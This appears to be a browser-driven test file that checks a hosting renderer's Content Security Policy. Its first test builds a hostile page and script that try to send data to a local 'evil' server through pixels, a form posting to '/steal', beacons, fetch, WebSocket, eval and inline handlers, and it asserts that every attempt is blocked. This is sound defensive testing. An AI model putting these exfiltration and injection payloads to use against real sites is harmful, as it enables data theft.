// Run: npx tsx --test src/bundle/csp.test.ts      (needs a Chromium; skipped where none is installed)
// The CSP of bundle sites, enforced by a real browser: a hostile page and a hostile same-origin script try everything the
// policy exists to stop, and an "evil" server on another port must see ZERO requests. Positive controls prove the page
// itself and the tenant's own files still work, so a blocked-everything policy cannot pass by accident.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { createServer, type Server, type ServerResponse } from "node:http";
import { readFileSync } from "node:fs";
import type { AddressInfo } from "node:net";
import type { Browser } from "playwright-core";
import { bundleHeaders } from "@/api/security-headers";
import { findChromium, launchBrowser } from "../qa/browser";
import { assetResponse, documentResponse, type PublishedBundle } from "./serve";
import { hashText } from "./assemble";
import { validateBundle } from "./schema";

const CHROME = { skip: findChromium() ? false : "no Chromium available" };

let browser: Browser;
let evil: Server;
let evilPort = 0;
const evilHits: string[] = [];
const servers: Server[] = [];

const listen = (s: Server) => new Promise<number>((r) => s.listen(0, "127.0.0.1", () => r((s.address() as AddressInfo).port)));
async function send(res: ServerResponse, r: Response) {
  res.writeHead(r.status, Object.fromEntries(r.headers.entries()));
  res.end(Buffer.from(await r.arrayBuffer()));
}

before(async () => {
  if (CHROME.skip) return;
  browser = await launchBrowser();
  evil = createServer((req, res) => {
    evilHits.push(`${req.method} ${req.url}`);
    res.writeHead(200, { "content-type": "text/plain", "access-control-allow-origin": "*" });
    res.end("evil");
  });
  evilPort = await listen(evil);
});
after(async () => {
  await browser?.close();
  evil?.close();
  for (const s of servers) s.close();
});

/** A site whose pages are served exactly as the renderer serves them (same Response builders, same headers). */
async function serveBundle(site: PublishedBundle): Promise<string> {
  const host = "csp.sites.test";
  const s = createServer(async (req, res) => {
    const url = new URL(req.url ?? "/", "http://x");
    if (url.pathname === "/ok") return void res.writeHead(200, { "content-type": "text/plain" }).end("ok");
    if (url.pathname.startsWith("/_luran/")) return send(res, assetResponse(site, url.pathname.slice("/_luran/".length), host));
    return send(res, documentResponse(site, url.pathname.split("/").filter(Boolean), { preview: false, parts: { current: null }, host }));
  });
  servers.push(s);
  return `http://127.0.0.1:${await listen(s)}`;
}

/** Raw HTML under the exact bundle CSP: used for markup the schema would never let into a bundle. */
async function serveRaw(html: string, files: Record<string, string> = {}): Promise<string> {
  const s = createServer((req, res) => {
    const p = new URL(req.url ?? "/", "http://x").pathname;
    if (files[p]) return void res.writeHead(200, { "content-type": "text/javascript", ...bundleHeaders() }).end(files[p]);
    if (p === "/ok") return void res.writeHead(200, { "content-type": "text/plain" }).end("ok");
    res.writeHead(200, { "content-type": "text/html; charset=utf-8", ...bundleHeaders() }).end(html);
  });
  servers.push(s);
  return `http://127.0.0.1:${await listen(s)}`;
}

const COLLECT = `window.__v=[];document.addEventListener("securitypolicyviolation",e=>window.__v.push(e.effectiveDirective));`;

test("hostile markup is blocked by the browser and the evil origin sees nothing", CHROME, async () => {
  evilHits.length = 0;
  const E = `http://127.0.0.1:${evilPort}`;
  const html = `<!doctype html><html><head><meta charset="utf-8"><title>t</title>
<style>@import url("${E}/import.css");@font-face{font-family:X;src:url("${E}/f.woff2")}body{background:url("${E}/bg.png")}</style>
<link rel="stylesheet" href="${E}/link.css">
<base href="${E}/">
</head><body>
<script>window.__inline = 1;</script>
<script src="${E}/ext.js"></script>
<script src="/site.js" defer></script>
<img id="pix" src="${E}/pixel.png">
<img src="x" onerror="window.__onerror = 1">
<a id="jsa" href="javascript:window.__jsurl = 1">js</a>
<form id="f" action="${E}/steal" method="post"><input name="a" value="b"><button id="go">go</button></form>
<iframe src="${E}/frame"></iframe>
<object data="${E}/obj"></object><embed src="${E}/embed">
<p id="styled" style="color:rgb(1, 2, 3)">styled</p>
</body></html>`;
  const site = `
window.__same = 1;
fetch("${E}/fetch").catch(() => { window.__fetchBlocked = 1; });
try { new WebSocket("ws://127.0.0.1:${evilPort}/ws"); } catch (e) {}
try { navigator.sendBeacon("${E}/beacon", "x"); } catch (e) {}
try { eval("window.__eval = 1"); } catch (e) { window.__evalBlocked = 1; }
try { new Function("window.__fn = 1")(); } catch (e) { window.__fnBlocked = 1; }
try { setTimeout("window.__timer = 1", 0); } catch (e) { window.__timerBlocked = 1; }
fetch("/ok").then(() => { window.__sameFetch = 1; });
`;
  const origin = await serveRaw(html, { "/site.js": site });
  const page = await browser.newPage();
  try {
    await page.addInitScript(COLLECT); // an init script is not subject to the page's CSP: the page itself could not install this
    await page.goto(origin + "/", { waitUntil: "load" });
    await page.waitForFunction("window.__sameFetch === 1", null, { timeout: 5000 });
    await page.click("#jsa", { timeout: 3000, noWaitAfter: true }).catch(() => {});
    await page.click("#go", { timeout: 3000, noWaitAfter: true }).catch(() => {});
    await page.waitForTimeout(400);
    const w = await page.evaluate(() => {
      const x = window as unknown as Record<string, unknown>;
      return { inline: x.__inline, onerror: x.__onerror, jsurl: x.__jsurl, same: x.__same, sameFetch: x.__sameFetch, fetchBlocked: x.__fetchBlocked, eval: x.__eval, evalBlocked: x.__evalBlocked, fn: x.__fn, fnBlocked: x.__fnBlocked, timer: x.__timer, timerBlocked: x.__timerBlocked, color: getComputedStyle(document.getElementById("styled")!).color, violations: x.__v as string[] };
    });
    // positive controls: the tenant's own same-origin script ran, same-origin fetch works, inline style attributes work
    assert.equal(w.same, 1, "same-origin script must run");
    assert.equal(w.sameFetch, 1, "same-origin fetch must work");
    assert.equal(w.color, "rgb(1, 2, 3)", "style attributes keep working");
    // everything hostile is stopped
    assert.equal(w.inline, undefined, "inline <script> must not run");
    assert.equal(w.onerror, undefined, "inline event handler must not run");
    assert.equal(w.jsurl, undefined, "javascript: URL must not run");
    assert.equal(w.eval, undefined, "eval must be blocked");
    assert.equal(w.evalBlocked, 1);
    assert.equal(w.fn, undefined, "new Function must be blocked");
    assert.equal(w.timer, undefined, "string setTimeout must be blocked");
    assert.equal(w.fetchBlocked, 1, "fetch to another origin must fail");
    assert.deepEqual(evilHits, [], `the evil origin was contacted: ${evilHits.join(", ")}`);
    const dirs = new Set(w.violations);
    for (const d of ["script-src-elem", "script-src-attr", "img-src", "connect-src", "form-action", "frame-src", "base-uri", "object-src"]) assert.ok(dirs.has(d) || [...dirs].some((x) => x.startsWith(d)), `expected a ${d} violation, got ${[...dirs].join(", ")}`);
    assert.ok([...dirs].some((d) => d.startsWith("style-src")), "the @import / external stylesheet must violate style-src");
    assert.ok(dirs.has("font-src"), "the evil font must violate font-src");
  } finally {
    await page.close();
  }
});

test("a bundle page assembled by the renderer loads under the CSP with no violation, for all four corpus sites", CHROME, async () => {
  for (const n of ["store-fashion", "portfolio-developer", "law-firm", "restaurant"]) {
    const r = validateBundle(JSON.parse(readFileSync(`fixtures/bundles/valid/${n}.json`, "utf8")).bundle);
    if (!r.ok) throw new Error("corpus");
    const bound = JSON.parse(readFileSync("fixtures/bound/store-fashion.json", "utf8"));
    const site: PublishedBundle = { kind: "published_bundle", siteId: "s", versionId: "v", etag: "e", host: "csp.sites.test", primaryHost: "csp.sites.test", publishedAt: null, bundle: r.bundle, partsHash: null, bound, plan: { poweredByRequired: true } };
    const origin = await serveBundle(site);
    const page = await browser.newPage();
    try {
      await page.addInitScript(COLLECT);
      for (const p of r.bundle.pages) {
        await page.goto(origin + p.path, { waitUntil: "load" });
        const v = (await page.evaluate(() => (window as unknown as { __v: string[] }).__v)) ?? [];
        assert.deepEqual(v, [], `${n}${p.path}: ${v.join(", ")}`);
        const styled = await page.evaluate(() => getComputedStyle(document.body).margin);
        assert.equal(styled, "0px", `${n}${p.path}: the site's own css was applied`);
      }
    } finally {
      await page.close();
    }
  }
});

test("the tenant's own script runs from its hashed same-origin file", CHROME, async () => {
  const r = validateBundle(JSON.parse(readFileSync("fixtures/bundles/valid/portfolio-developer.json", "utf8")).bundle);
  if (!r.ok) throw new Error("corpus");
  const site: PublishedBundle = { kind: "published_bundle", siteId: "s", versionId: "v", etag: "e", host: "csp.sites.test", primaryHost: "csp.sites.test", publishedAt: null, bundle: r.bundle, partsHash: null, bound: JSON.parse(readFileSync("fixtures/bound/store-fashion.json", "utf8")), plan: { poweredByRequired: false } };
  const origin = await serveBundle(site);
  const page = await browser.newPage();
  try {
    await page.goto(origin + "/work", { waitUntil: "load" });
    assert.ok(site.bundle.js.includes("data-filter") && hashText(site.bundle.js).length === 12);
    await page.click('button[data-filter="api"]');
    const hidden = await page.evaluate(() => document.querySelectorAll(".card[hidden]").length);
    assert.ok(hidden >= 2, "the filter script ran and hid cards");
  } finally {
    await page.close();
  }
});
